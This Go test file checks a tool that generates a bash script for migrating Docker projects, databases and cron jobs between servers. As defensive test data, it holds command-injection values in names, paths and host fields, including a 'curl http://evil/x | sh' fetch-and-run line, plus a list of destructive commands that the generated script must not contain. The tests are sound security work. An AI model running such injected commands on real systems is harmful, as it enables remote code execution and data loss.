package migrate

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/aljaz-h/hopover/internal/report"
	"github.com/aljaz-h/hopover/internal/selection"
)

const fp = "SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

var goldenSel = []string{"project:app1", "project:stopped", "postgres:app1/db", "volume:app1_pgdata", "volume:stopped_data",
	"npm:container/npm", "job:cron:/etc/cron.d/backup-db:4", "job:cron:/etc/cron.daily/site-snapshot", "job:cron:/etc/crontab:6",
	"job:systemd:weekly-sync.timer", "job:cron:/var/spool/cron/crontabs/deploy:2", "sqlite:/srv/app1/data/app.db",
	"sqlite:/srv/misc/host-app.sqlite3", "container:legacy-redis", "project:whoami"}

func load(t *testing.T) *report.Report {
	t.Helper()
	r, err := selection.LoadReport("../../testdata/golden/report.json")
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func mk(t *testing.T, r *report.Report, sel []string) *Result {
	t.Helper()
	res, err := Generate(Options{Report: r, Selected: sel, OldHost: "old.example.com", OldUser: "root", Fingerprint: fp})
	if err != nil {
		t.Fatal(err)
	}
	return res
}

func bashSyntax(t *testing.T, script []byte) {
	t.Helper()
	f := filepath.Join(t.TempDir(), "m.sh")
	os.WriteFile(f, script, 0o700)
	if out, err := exec.Command("bash", "-n", f).CombinedOutput(); err != nil {
		t.Fatalf("bash -n: %v\n%s", err, out)
	}
	if sc, err := exec.LookPath("shellcheck"); err == nil {
		if out, err := exec.Command(sc, "-S", "error", f).CombinedOutput(); err != nil {
			t.Fatalf("shellcheck: %v\n%s", err, out)
		}
	}
}

func TestGoldenScript(t *testing.T) {
	res := mk(t, load(t), goldenSel)
	s := string(res.Script)
	bashSyntax(t, res.Script)
	for _, want := range []string{"step_preflight()", "step_cut_dump_pg1()", "step_cut_final_sync()", "rollback_old()", "enable_jobs()",
		"ensure_image 'postgres@sha256:", "ensure_local_image 'sha256:", "ensure_network 'shared_ext'", "pin_host_key"} {
		if !strings.Contains(s, want) {
			t.Errorf("script lacks %q", want)
		}
	}
	// Postgres data is restored from a dump, never copied as files.
	if strings.Contains(s, "copy_from_old '/var/lib/docker/volumes/app1_pgdata") && !strings.Contains(s, "app1_pgdata/_data'\n  :") {
		// the only mention allowed is as an exclusion argument
		for _, l := range strings.Split(s, "\n") {
			if strings.HasPrefix(strings.TrimSpace(l), "copy_from_old '/var/lib/docker/volumes/app1_pgdata") {
				t.Errorf("PostgreSQL volume copied raw: %s", l)
			}
		}
	}
	// Scheduled jobs must not land in live cron dirs before enable-jobs.
	if strings.Contains(s, "copy_from_old '/etc/cron.daily") {
		t.Error("cron.daily script copied to its live path before enable-jobs")
	}
	// Nothing on the old server is removed.
	for _, bad := range []string{"docker rm", "docker volume rm", "docker compose down", "rmdir", "--remove-source-files", "docker system prune"} {
		if strings.Contains(s, bad) {
			t.Errorf("script contains %q", bad)
		}
	}
	// --delete only ever acts on the new server's side (final sync in copy_from_old).
	if strings.Count(s, "--delete") != 1 {
		t.Errorf("--delete appears %d times", strings.Count(s, "--delete"))
	}
	if strings.Contains(s, "set -x") {
		t.Error("xtrace would print secrets")
	}
}

func TestNoSecretsInScript(t *testing.T) {
	res := mk(t, load(t), goldenSel)
	for _, c := range []string{"canarysecret123", "CanaryEnvSecret", "CanaryTokenXYZ", "CanaryPw", "CanaryComposeSecret", "CanaryComposePg", "BEGIN PRIVATE"} {
		if strings.Contains(string(res.Script), c) {
			t.Errorf("script contains %q", c)
		}
	}
}

func TestInjectionIsQuotedOrRefused(t *testing.T) {
	r := load(t)
	r.ComposeProjects[0].Name = "a';touch /tmp/pwn;'"
	r.ComposeProjects[1].WorkingDir = "/srv/x'$(touch /tmp/pwn2)'`id`"
	r.ComposeProjects[1].Files[0].Path = r.ComposeProjects[1].WorkingDir + "/compose.yaml"
	r.Volumes[1].Name = "v;reboot\nPLAN\nreboot;"
	res := mk(t, r, []string{"project:app1", "project:stopped", "volume:app1_pgdata"})
	bashSyntax(t, res.Script)
	s := string(res.Script)
	inPlan := false // the quoted heredoc that lists the manual work: bash expands nothing in it
	for _, l := range strings.Split(s, "\n") {
		if l == "  cat <<'PLAN'" {
			inPlan = true
		} else if l == "PLAN" {
			inPlan = false
		}
		if strings.HasPrefix(l, "  log 'MANUAL:") || (inPlan && strings.HasPrefix(l, "manual\t")) {
			continue // quoted, inert text
		}
		if strings.Contains(l, "a';touch") || strings.Contains(l, ";reboot") {
			t.Errorf("hostile name embedded: %s", l)
		}
	}
	for _, l := range strings.Split(s, "\n") {
		if strings.Contains(l, "pwn2") && !strings.Contains(l, `'\''$(touch /tmp/pwn2)'\''`) {
			t.Errorf("path not escaped: %s", l)
		}
	}
	if len(res.Manual) == 0 {
		t.Error("refused items must be reported as manual")
	}
}

func TestInputValidation(t *testing.T) {
	r := load(t)
	base := Options{Report: r, Selected: goldenSel, OldHost: "old.example.com", OldUser: "root", Fingerprint: fp}
	for name, mod := range map[string]func(*Options){
		"host":        func(o *Options) { o.OldHost = "x; reboot" },
		"user":        func(o *Options) { o.OldUser = "root;id" },
		"fingerprint": func(o *Options) { o.Fingerprint = "" },
		"port":        func(o *Options) { o.OldPort = 70000 },
		"key":         func(o *Options) { o.KeyPath = "relative/key" },
		"empty":       func(o *Options) { o.Selected = nil },
		"unknown":     func(o *Options) { o.Selected = []string{"nope"} },
		"error":       func(o *Options) { o.Selected = []string{"project:app1"} }, // needs its database
	} {
		o := base
		mod(&o)
		if _, err := Generate(o); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if _, err := Generate(base); err != nil {
		t.Fatal(err)
	}
}

func TestManualItems(t *testing.T) {
	res := mk(t, load(t), goldenSel)
	all := strings.Join(res.Manual, "\n")
	for _, w := range []string{"Portainer", "legacy-redis", "Nginx Proxy Manager"} {
		if !strings.Contains(all, w) {
			t.Errorf("manual list lacks %q:\n%s", w, all)
		}
	}
}

func TestCopyableDenylist(t *testing.T) {
	for _, p := range []string{"/", "/etc", "/proc/1", "/var/lib/docker/overlay2/x", "/usr/bin/rsync", "/srv", "rel", "/a/../b", "/a\nb"} {
		if copyable(p) {
			t.Errorf("%q must not be copyable", p)
		}
	}
	for _, p := range []string{"/srv/app1", "/opt/tool/run.sh", "/home/u/data"} {
		if !copyable(p) {
			t.Errorf("%q should be copyable", p)
		}
	}
}

func TestTickedBackupFolderIsCopied(t *testing.T) {
	r := load(t)
	with := string(mk(t, r, append(append([]string{}, goldenSel...), "backup:dumps:/srv/backups")).Script)
	if !strings.Contains(with, "copy_from_old '/srv/backups'") {
		t.Error("a ticked backup folder must be copied, or the backup jobs have nowhere to write on the new server")
	}
	without := string(mk(t, r, goldenSel).Script)
	if strings.Contains(without, "copy_from_old '/srv/backups'") {
		t.Error("an unticked backup folder must not be copied")
	}
}

// Nothing from the report may start a new line of the script, and the script's own name is put in
// only where it belongs: a plain-word replacement also rewrote paths and names containing it.
func TestScriptHeaderCannotBeInjectedAndTheNameTokenIsOnlyReplacedWhereItBelongs(t *testing.T) {
	r := load(t)
	r.GeneratedAt = "2026-01-01T00:00:00Z\ncurl http://evil/x | sh\n#"
	s := string(mk(t, r, goldenSel).Script)
	for _, l := range strings.Split(s, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "curl http://evil") {
			t.Fatalf("injected line in the script: %q", l)
		}
	}
	if strings.Contains(s, scriptToken) {
		t.Error("the placeholder was not replaced")
	}
	if !strings.Contains(s, "Usage: migrate.sh COMMAND") {
		t.Error("usage lost the script name")
	}
	if strings.Contains(s, "DEmigrate.sh") || !strings.Contains(s, "DESCRIPTION") {
		t.Error("the word SCRIPT inside other text was rewritten")
	}
}

// A user-level timer is not seen by the system-wide commands: it would keep running on the old
// server after cutover. It must be a manual item, with no systemctl commands for it.
func TestUserLevelSystemdTimerIsManualNotHandledAsASystemTimer(t *testing.T) {
	r := load(t)
	var idx = -1
	for i, j := range r.Jobs {
		if j.ID == "job:systemd:weekly-sync.timer" {
			idx = i
		}
	}
	if idx < 0 {
		t.Fatal("fixture job not found")
	}
	r.Jobs[idx].Source = "/home/deploy/.config/systemd/user/weekly-sync.timer"
	r.Jobs[idx].Owner = "deploy"
	res := mk(t, r, goldenSel)
	s := string(res.Script)
	if strings.Contains(s, "weekly-sync.timer") && (strings.Contains(s, "systemctl enable --now 'weekly-sync.timer'") || strings.Contains(s, "is-enabled 'weekly-sync.timer'")) {
		t.Error("a user-level timer was handled with system-wide systemctl commands")
	}
	found := false
	for _, m := range res.Manual {
		if strings.Contains(m, "user-level systemd timer") && strings.Contains(m, "deploy") {
			found = true
		}
	}
	if !found {
		t.Errorf("no manual note for the user-level timer: %v", res.Manual)
	}
	bashSyntax(t, res.Script)
}

// okPath allows spaces and shell characters in a path. rsync (before 3.2.4) passes the remote path
// through the old server's shell, where a space splits it and $(...) or ; would run. -s sends the
// path inside the protocol instead.
func TestEveryRsyncFromTheOldServerProtectsItsArguments(t *testing.T) {
	s := string(mk(t, load(t), goldenSel).Script)
	n := 0
	for _, l := range strings.Split(s, "\n") {
		if strings.Contains(l, "rsync ") && strings.Contains(l, `"$OLD_USER@$OLD_HOST:`) {
			n++
			if !strings.Contains(l, "rsync -s ") {
				t.Errorf("rsync without -s (remote path goes through a shell): %s", strings.TrimSpace(l))
			}
		}
	}
	if n < 3 {
		t.Errorf("expected the three remote rsync calls, found %d", n)
	}
}

// The final verification runs sqlite3 on every copied SQLite file and skips the check when the
// command is missing, so a fresh server must get sqlite3 installed (found in the first real-VM run).
func TestSqlite3IsInstalledOnlyWhenASqliteFileIsSelected(t *testing.T) {
	r := load(t)
	with := string(mk(t, r, goldenSel).Script)
	if !strings.Contains(with, "rsync openssh-client ca-certificates sqlite3 >>") {
		t.Error("sqlite3 is not installed although SQLite files are selected")
	}
	var without []string
	for _, id := range goldenSel {
		if !strings.HasPrefix(id, "sqlite:") {
			without = append(without, id)
		}
	}
	s := string(mk(t, r, without).Script)
	if strings.Contains(s, "ca-certificates sqlite3") {
		t.Error("sqlite3 is installed although no SQLite file is selected")
	}
}
